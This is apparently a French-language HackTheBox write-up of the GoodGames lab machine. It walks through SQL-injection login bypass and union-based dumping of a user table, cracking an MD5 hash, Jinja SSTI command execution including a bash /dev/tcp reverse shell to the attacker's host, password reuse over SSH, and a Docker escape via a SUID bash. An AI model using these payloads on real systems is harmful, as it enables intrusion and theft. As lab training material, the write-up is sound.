---
description: >-
  GoodGames HackTheBox Easy Linux machine writeup covering Exploiting Union-Based SQL Injections, Hash Cracking Weak Algorithms, Password Reuse, and Exploiting SSTI, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# GoodGames HackTheBox Writeup
{% embed url="https://www.google.com/url?q=https://app.hackthebox.com/machines/446&sa=D&source=calendar&usd=2&usg=AOvVaw2ko0ihHJ569fSXeaF46YAQ" %}

{% hint style="warning" %}
**Skills:**

* Exploiting Union-Based SQL Injections
* Hash Cracking Weak Algorithms
* Password Reuse
* Exploiting SSTI
* Basics of Docker Breakouts
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1304).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1305).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.130 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1306).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80)

<figure><img src="../../../.gitbook/assets/image (1307).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80 10.10.11.130 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1309).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (1310).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1311).png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires :**

Nous utilisons Gobuster pour rechercher des répertoires sur le site:

```bash
gobuster dir -u http://GoodGames.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 --exclude-length 9265
```

on trouve un repertoire signup

<figure><img src="../../../.gitbook/assets/image (1313).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1312).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Sql Injection:

En utilisant **Burp Suite**, on peut intercepter la requête nous permettant de tester l'injection SQL.

<figure><img src="../../../.gitbook/assets/image (1316).png" alt=""><figcaption></figcaption></figure>

### Injection SQL de Base:

Pour contourner l'authentification avec une injection simple, on utilise :

```bash
admin ' or 1=1-- -
```

<figure><img src="../../../.gitbook/assets/image (1317).png" alt=""><figcaption></figcaption></figure>

Ce type d'injection force la condition à être toujours vraie (`1=1`), permettant l'accès au panneau admin en contournant les contrôles d'identification.

<figure><img src="../../../.gitbook/assets/image (1318).png" alt=""><figcaption></figcaption></figure>

### Injection basée sur l'UNION

Avec une injection **Union-Based SQL**, on essaie de déterminer le nombre de colonnes pour structurer les requêtes de manière compatible avec la base de données. Exemple :

```bash
admin' union select 1,2,3,4-- -
```

Le serveur retourne une réponse indiquant un "login successful," montrant qu'il y a 4 colonnes.

<figure><img src="../../../.gitbook/assets/image (1323).png" alt=""><figcaption></figcaption></figure>

#### Lister les Bases de Données

Pour lister le nom de la base de données actuelle, on utilise :

```bash
admin' union select 1,2,3,database()-- -&password=admin
```

<figure><img src="../../../.gitbook/assets/image (1325).png" alt=""><figcaption></figcaption></figure>

Ensuite, pour obtenir toutes les bases de données disponibles :

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(schema_name) from information_schema.schemata-- -&password=admin
```
{% endcode %}

Résultat : `information_schema`, `main`

<figure><img src="../../../.gitbook/assets/image (1326).png" alt=""><figcaption></figcaption></figure>

#### Lister les Tables

Après avoir identifié la base `main`, on liste les tables de cette base pour explorer les structures stockées :

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(table_name) from information_schema.tables where table_schema='main'-- -
```
{% endcode %}

Tables trouvées : `blog`, `blog_comments`, `users`.

<figure><img src="../../../.gitbook/assets/image (1327).png" alt=""><figcaption></figcaption></figure>

Lister les Colonnes d'une Table

Pour la table `users`, on liste les colonnes disponibles :

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(column_name) from information_schema.columns where table_schema='main' and table_name='user' -- -
```
{% endcode %}

Colonnes trouvées : `email`, `id`, `name`, `password`.

<figure><img src="../../../.gitbook/assets/image (1328).png" alt=""><figcaption></figcaption></figure>

#### Extraction des Données Utilisateur

On extrait ensuite les données de la table `users` :

{% code overflow="wrap" %}
```sql
admin' union select 1,2,3,group_concat(name,':',email,':',password) from main.user -- -
```
{% endcode %}

USER: `Admin`

EMAIL: `admin@goodgames.htb`

PASSWORD (hash): `2b22337f218b2d82dfc3b6f77e7cb8ec`

<figure><img src="../../../.gitbook/assets/image (1329).png" alt=""><figcaption></figcaption></figure>

### Décryptage du Mot de Passe

On peut utiliser **CrackStation** pour décrypter le hash MD5 obtenu et récupérer le mot de passe en clair.

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/image (1330).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SSTI:

### Accès à un Sous-domaine

Pour accéder à un sous-domaine admin découvert, ajoute-le dans le fichier `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/image (1319).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1320).png" alt=""><figcaption></figcaption></figure>

Enfin, avec les identifiants **admin**, on peut s’authentifier sur ce sous-domaine.

`admin:superadministrator`

<figure><img src="../../../.gitbook/assets/image (1331).png" alt=""><figcaption></figcaption></figure>

Dans le sous-domaine, vous trouverez un onglet **Settings** où vous pouvez modifier les informations de l'utilisateur admin (nom complet, date de naissance et téléphone).

<figure><img src="../../../.gitbook/assets/image (1294).png" alt=""><figcaption></figcaption></figure>

Si, dans le formulaire "nom complet", vous tentez d'exécuter une attaque SSTI, le serveur est vulnérable. Pour tester cela avec les `{{ }}`, essayons de voir s'il interprète le calcul :

```python
{{1+1}}
```

<figure><img src="../../../.gitbook/assets/image (1295).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous allons exécuter des commandes (par exemple, `id`) :

```python
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

On découvre qu'il est dans le groupe `root`.

<figure><img src="../../../.gitbook/assets/{618B071D-718C-41A7-A0D3-215BFB9B750B}.png" alt=""><figcaption></figcaption></figure>

Nous allons réaliser un reverse shell pour accéder au serveur

```python
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/10.10.14.5/443 0>&1"').read() }}
```

Nous nous mettons en écoute sur le port 443 sur notre machine d'attaque :

```bash
nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (1296).png" alt=""><figcaption></figcaption></figure>

### **Flag : user.txt** :)

<figure><img src="../../../.gitbook/assets/image (1297).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

Une fois que vous avez accès au serveur Linux, voici les commandes à effectuer pour le traitement dans le terminal :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable.

### Docker Escape:

Nous observons que l’adresse IP n'est pas celle de la machine (IP machine : 10.10.11.130 ; IP conteneur Docker : 172.19.0.2).

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1298).png" alt=""><figcaption></figcaption></figure></div>

Nous allons scanner les ports de manière manuelle, puisque `nmap` n'est pas installé sur la passerelle (172.19.0.1) :

```bash
for PORT in {0..1000}; do timeout 1 bash -c "</dev/tcp/172.19.0.1/$PORT
&>/dev/null" 2>/dev/null && echo "port $PORT is open"; done
```

Nous observons que le port 22 est ouvert (en interne), donc nous pouvons nous connecter par SSH.

```bash
for PORT in {0..1000}; do timeout 1 bash -c "</dev/tcp/172.19.0.1/$PORT&>/dev/null" 2>/dev/null && echo "port $PORT is open"; done
```

<figure><img src="../../../.gitbook/assets/image (1299).png" alt=""><figcaption></figcaption></figure>

Si nous essayons de nous connecter avec le compte root en utilisant le mot de passe `superadministrator`, nous ne pouvons pas nous connecter, mais avec `augustus`, nous réussissons à obtenir un shell.

<figure><img src="../../../.gitbook/assets/image (1300).png" alt=""><figcaption></figcaption></figure>

### Bash SUID depuis le Docker

Puisque dans le conteneur Docker, nous sommes root, nous allons copier le binaire bash depuis le host normal de la machine dans le répertoire home de `augustus` :

```
cp /bin/bash .
```

<figure><img src="../../../.gitbook/assets/image (1301).png" alt="" width="556"><figcaption></figcaption></figure>

Depuis le root du Docker, nous allons autoriser le groupe root pour ce fichier bash et les permissions SUID afin qu'il s'exécute comme root :

```bash
chown root:root bash
chmod 4777 bash
```

Nous retournons sur le SSH et nous voyons :

`-rwsrwxrwx 1 root root 1234376 Oct 28 11:35 bash`

<figure><img src="../../../.gitbook/assets/image (1302).png" alt=""><figcaption></figcaption></figure>

### **Obtention du flag root :)**

`./bash -p`

<figure><img src="../../../.gitbook/assets/image (1303).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{0BBA635D-1E6A-429D-9945-FBBFA6784D00}.png" alt="" width="528"><figcaption></figcaption></figure>
